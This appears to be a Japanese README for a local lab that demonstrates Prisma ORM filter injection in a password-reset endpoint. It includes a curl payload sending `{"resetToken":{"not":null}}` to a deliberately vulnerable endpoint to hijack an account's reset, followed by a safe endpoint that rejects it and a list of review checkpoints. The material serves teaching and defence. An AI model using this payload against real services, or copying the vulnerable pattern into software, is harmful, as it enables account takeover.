# Prisma Filter Leak Lab

`where` にユーザー入力を直結したときの危険性を、最小構成で検証するためのサンプルです。

## 1. セットアップ

```bash
cd /Users/yamaguchimasafumi/prog/Prisma-yabai/prisma-filter-leak-lab
npm install
npm run setup
npm run dev
```

ポート制限がある環境では HTTP 起動確認の代わりに次を使えます。

```bash
npm run repro:query
```

## 2. データ確認

```bash
curl -s http://localhost:3100/debug/users | jq
```

## 3. 正常ケース（脆弱エンドポイント）

```bash
curl -s -X POST http://localhost:3100/vuln/reset-password \
  -H 'Content-Type: application/json' \
  -d '{"resetToken":"token-alice-123","password":"new-password-1"}'
```

## 4. バイパス再現例（脆弱エンドポイント）

`resetToken` を文字列ではなくオブジェクトで送ると、Prisma の filter 構文として解釈されるケースを確認できます。

```bash
curl -s -X POST http://localhost:3100/vuln/reset-password \
  -H 'Content-Type: application/json' \
  -d '{"resetToken":{"not":null},"password":"attacker-password"}'
```

この payload は「`resetToken` が `null` でない最初のユーザー」を拾える可能性があります。

## 5. 防御ケース

同じ payload を `safe` 側に送ると拒否されます。

```bash
curl -s -X POST http://localhost:3100/safe/reset-password \
  -H 'Content-Type: application/json' \
  -d '{"resetToken":{"not":null},"password":"attacker-password"}'
```

## 調査観点

1. 入力値の型を「型アサーション」ではなく実行時検証で固定できているか  
2. `where` に user-controlled object を流し込んでいないか  
3. Prisma クエリログを有効化して、想定外の演算子（`not`, `contains`, `startsWith` など）が使われていないか

## 参考キーワード

- `Prisma where input validation`
- `Prisma findFirstOrThrow filter operators`
- `OWASP API8:2023 Security Misconfiguration`
- `Mass assignment / object injection`
